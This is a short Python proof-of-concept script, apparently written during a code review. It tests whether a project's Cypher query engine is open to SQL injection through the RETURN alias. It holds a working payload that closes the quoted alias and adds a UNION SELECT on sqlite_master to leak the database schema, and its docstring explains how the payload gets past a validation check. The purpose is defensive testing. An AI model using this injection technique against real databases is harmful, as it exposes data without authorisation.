"""Blocker probe (review round 3): RETURN expression is pasted into the SQL alias.

`alias = f' AS "{item.expression}"'` uses the raw AST text. A backtick identifier
that starts with a known aggregate passes `_translate_return_expr`, contains ".",
and then closes the quote to inject `UNION ...`.
"""
from __future__ import annotations

import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from src.core.graph import NodeLabel, PropertyGraph  # noqa: E402
from src.core.search.cypher_engine import query_graph  # noqa: E402

PAYLOAD = (
    "MATCH (m) RETURN `count(m) x.y\", 1 FROM nodes AS m UNION "
    "SELECT sql, 2 FROM sqlite_master /*`"
)


def main() -> int:
    tmp = Path(tempfile.mkdtemp(prefix="cypher-alias2-")) / "graph.db"
    pg = PropertyGraph(tmp)
    pg.add_node(name="visible_node", label=NodeLabel.FUNCTION, file_path="a.py")

    r = query_graph(pg, PAYLOAD)
    print(f"error={r.get('error')!r}")
    print(f"results={str(r.get('results'))[:300]}")

    leaked = any("CREATE TABLE" in str(v) for row in (r.get("results") or []) for v in row.values())
    print(f"\nALIAS INJECTION: {'CONFIRMED' if leaked else 'not reproduced'}")
    return 1 if leaked else 0


if __name__ == "__main__":
    raise SystemExit(main())
